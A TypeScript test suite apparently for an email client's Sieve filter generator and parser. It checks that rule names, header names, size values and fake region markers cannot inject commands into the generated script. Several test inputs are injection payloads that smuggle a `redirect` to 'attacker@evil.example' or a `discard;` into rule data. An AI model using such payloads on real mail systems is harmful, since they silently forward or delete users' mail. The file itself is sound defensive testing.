import { describe, it, expect } from 'vitest';
import { generateScript } from '../generator';
import { parseScript } from '../parser';
import type { FilterRule } from '@/lib/jmap/sieve-types';
import { dropPluginSections, extractPluginSections, pluginSectionIds } from '../plugin-sections';
import { extractServerRules } from '../server-rules';
import { buildSuggestions } from '@/lib/filters/quick-rules';

describe('rule data that could become commands', () => {
  // Rule names and a few condition fields went into the script unescaped:
  // a "*/" in a name closed the metadata comment, a line break left the
  // "# Rule:" comment, and a header name or size value could close its
  // string or number and add commands. Rules arrive from plugins with
  // filters:write and from imported filter sets, not only from the editor.

  function rule(overrides: Partial<FilterRule> = {}): FilterRule {
    return {
      id: 'r1',
      name: 'Receipts',
      enabled: true,
      matchType: 'all',
      conditions: [{ field: 'subject', comparator: 'contains', value: 'receipt' }],
      actions: [{ type: 'mark_read' }],
      stopProcessing: false,
      ...overrides,
    };
  }

  /** The script with every comment removed: what Sieve actually executes. */
  function commands(script: string): string {
    return script.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*#.*$/gm, '');
  }

  describe('generateScript with hostile rule data', () => {
    it('keeps a "*/" in a rule name inside the metadata comment', () => {
      const name = 'Receipts */ redirect "attacker@evil.example"; /* x';
      const script = generateScript([rule({ name })]);
      expect(commands(script)).not.toContain('attacker@evil.example');

      const parsed = parseScript(script);
      expect(parsed.rules[0]?.name).toBe(name);
    });

    it('keeps a multi-line rule name on its comment line', () => {
      const script = generateScript([rule({ name: 'Receipts\nredirect "attacker@evil.example";' })]);
      expect(commands(script)).not.toContain('attacker@evil.example');
      expect(script).toContain('# Rule: Receipts redirect');
    });

    it('leaves out a rule whose header name could close its string', () => {
      const script = generateScript([rule({
        conditions: [{ field: 'header', headerName: 'X-A" redirect "attacker@evil.example', comparator: 'contains', value: 'z' }],
      })]);
      // Not a header name the server accepts: the rule is skipped, so nothing
      // of it reaches the commands, and it stays in the metadata to be fixed.
      expect(commands(script)).not.toContain('attacker@evil.example');
      expect(commands(script)).not.toContain('header :contains');
      expect(parseScript(script).rules[0]?.conditions[0]?.headerName).toBe('X-A" redirect "attacker@evil.example');
    });

    it('refuses a size that is not a number', () => {
      const script = generateScript([rule({
        conditions: [{ field: 'size', comparator: 'greater_than', value: '1 { redirect "attacker@evil.example"; } if true' }],
      })]);
      expect(commands(script)).not.toContain('attacker@evil.example');
      expect(script).toContain('size :over 0');
    });

    it('keeps a size with a quantifier', () => {
      const script = generateScript([rule({
        conditions: [{ field: 'size', comparator: 'greater_than', value: '10M' }],
      })]);
      expect(script).toContain('size :over 10M');
    });
  });
});

describe('region markers in rule data', () => {
  // Markers that set a region of the filters script apart (a plugin section,
  // the server rules region) are comment lines. A rule's value can hold the
  // same lines inside a quoted string. Read as a region, that data came back
  // as live Sieve on the next save: a subject like the one below turned into
  // a `discard;` that dropped every message no earlier rule had filed.

  /** What Sieve runs: the script without comments and strings. */
  function commands(script: string): string {
    return script
      .replace(/^text:[ \t]*\r?\n[\s\S]*?^\.\r?$/gm, '""')
      .replace(/\/\*[\s\S]*?\*\//g, '')
      .replace(/"(?:[^"\\]|\\.)*"/g, '""')
      .replace(/^\s*#.*$/gm, '');
  }

  const FAKE_SECTION = 'receipt\n# BEGIN zz (managed by q)\ndiscard;\n# END zz\nend';
  const FAKE_SERVER_RULES = 'receipt\n# --- Server rules (managed outside Bulwark) ---\ndiscard;\n# --- End of server rules ---\nend';

  function ruleWith(value: string): FilterRule {
    return {
      id: 'r1',
      name: 'Receipts',
      enabled: true,
      matchType: 'all',
      conditions: [{ field: 'subject', comparator: 'contains', value }],
      actions: [{ type: 'mark_read' }],
      stopProcessing: false,
    };
  }

  /**
   * A script an earlier build saved for a rule whose value held line breaks:
   * the value went into the quoted string and the metadata as it was.
   */
  function savedByEarlierBuild(value: string): string {
    const script = generateScript([ruleWith('PLACEHOLDER')]);
    // The metadata comes first: its value before the one in the rule.
    return script
      .replace('"value":"PLACEHOLDER"', () => `"value":${JSON.stringify(value)}`)
      .replace('"PLACEHOLDER"', () => `"${value.replace(/\\/g, '\\\\').replace(/"/g, '\\"')}"`);
  }

  /** Read `script` and save it again, as the filters page does. */
  function resave(script: string): string {
    const parsed = parseScript(script);
    return generateScript(parsed.rules, parsed.vacation, {
      externalRequires: parsed.externalRequires,
      serverRules: parsed.serverRules,
      pluginSections: parsed.pluginSections,
    });
  }

  describe('region markers inside a rule value', () => {
    it.each([
      ['a plugin section', FAKE_SECTION],
      ['the server rules region', FAKE_SERVER_RULES],
    ])('a script saved with %s in a string never runs it after the next save', (_label, value) => {
      const old = savedByEarlierBuild(value);
      // The rule's string holds the raw line breaks; nothing runs yet.
      expect(old).toContain('"Subject" "receipt\n#');
      expect(JSON.parse(old.slice(old.indexOf('{'), old.indexOf('@metadata:end')).trim()).rules[0].conditions[0].value).toBe(value);
      expect(commands(old)).not.toMatch(/discard;/);

      const parsed = parseScript(old);
      expect(parsed.pluginSections).toBeUndefined();
      expect(parsed.serverRules).toBeUndefined();

      const next = resave(old);
      expect(commands(next)).not.toMatch(/discard;/);
      // And it stays that way on the save after.
      expect(commands(resave(next))).not.toMatch(/discard;/);
    });

    it('a script from another client keeps a marker in a string as data', () => {
      const script = [
        'require ["imap4flags"];',
        `if header :contains "Subject" "${FAKE_SECTION}" {`,
        '    addflag "\\\\Seen";',
        '}',
        '',
      ].join('\n');
      expect(extractPluginSections(script).sections).toEqual([]);
      expect(pluginSectionIds(script)).toEqual([]);
      expect(dropPluginSections(script, () => true)).toBe(script);
      expect(commands(resave(script))).not.toMatch(/discard;/);
    });

    it('a marker inside a text: block or a bracketed comment is no section', () => {
      const inText = [
        'require ["vacation"];',
        'vacation :subject "Away" text:',
        'I am away.',
        '# BEGIN zz (managed by q)',
        'discard;',
        '# END zz',
        '.',
        ';',
        '',
      ].join('\n');
      const inComment = [
        '/*',
        '# BEGIN zz (managed by q)',
        'discard;',
        '# END zz',
        '*/',
        'keep;',
        '',
      ].join('\n');
      for (const script of [inText, inComment]) {
        expect(pluginSectionIds(script)).toEqual([]);
        expect(extractServerRules(script.replace(/# BEGIN zz \(managed by q\)/, '# --- Server rules (managed outside Bulwark) ---')
          .replace('# END zz', '# --- End of server rules ---')).serverRules).toBe('');
      }
    });

    it('a marker inside a block is no section', () => {
      const script = [
        'if true {',
        '# BEGIN zz (managed by q)',
        'discard;',
        '# END zz',
        '}',
        '',
      ].join('\n');
      expect(pluginSectionIds(script)).toEqual([]);
    });

    it('a section at the top level after such a string is still found', () => {
      const script = [
        `if header :contains "Subject" "${FAKE_SECTION}" { keep; }`,
        '# BEGIN tabs (managed by the Tabs plugin)',
        'if header :contains "from" "x" { addflag "$tabs"; }',
        '# END tabs',
        '',
      ].join('\n');
      expect(pluginSectionIds(script)).toEqual(['tabs']);
      const { sections, cleaned } = extractPluginSections(script);
      expect(sections[0].text).toBe([
        '# BEGIN tabs (managed by the Tabs plugin)',
        'if header :contains "from" "x" { addflag "$tabs"; }',
        '# END tabs',
      ].join('\n'));
      expect(cleaned).toContain(FAKE_SECTION);
    });
  });

  describe('line breaks in a one-line value', () => {
    it('the generator writes no line break into a header value', () => {
      const script = generateScript([ruleWith(FAKE_SECTION)]);
      const strings = [...script.matchAll(/"((?:[^"\\]|\\.)*)"/g)].map((m) => m[1]);
      expect(strings.some((s) => s.includes('# BEGIN zz'))).toBe(true);
      expect(strings.filter((s) => /[\r\n]/.test(s))).toEqual([]);
    });

    it('nor into a folder, a forward address or a keyword', () => {
      const rule: FilterRule = {
        ...ruleWith('x'),
        actions: [
          { type: 'move', value: 'Inbox\n# BEGIN a (managed by b)' },
          { type: 'forward', value: 'a@example.org\r\nb' },
          { type: 'add_label', value: 'tag\nx' },
        ],
      };
      const script = generateScript([rule]);
      const sieve = script.slice(script.indexOf('@metadata:end'));
      const strings = [...sieve.matchAll(/"((?:[^"\\]|\\.)*)"/g)].map((m) => m[1]);
      expect(strings.filter((s) => /[\r\n]/.test(s))).toEqual([]);
    });

    it('"Create rule" takes a subject with line breaks as one line', () => {
      const t = ((key: string, values?: Record<string, unknown>) => `${key}${values ? JSON.stringify(values) : ''}`) as never;
      const suggestions = buildSuggestions(
        { subject: `Re: ${FAKE_SECTION}`, to: [], cc: [] },
        { senders: [], domain: null, listId: null } as never,
        new Set(),
        new Set(),
        t,
      );
      const subject = suggestions.find((s) => s.id === 'subject');
      expect(subject).toBeDefined();
      const value = subject!.condition.value;
      const values = Array.isArray(value) ? value : [value];
      expect(values.join('')).toContain('# BEGIN zz');
      expect(values.filter((v) => /[\r\n]/.test(v))).toEqual([]);
    });
  });
});
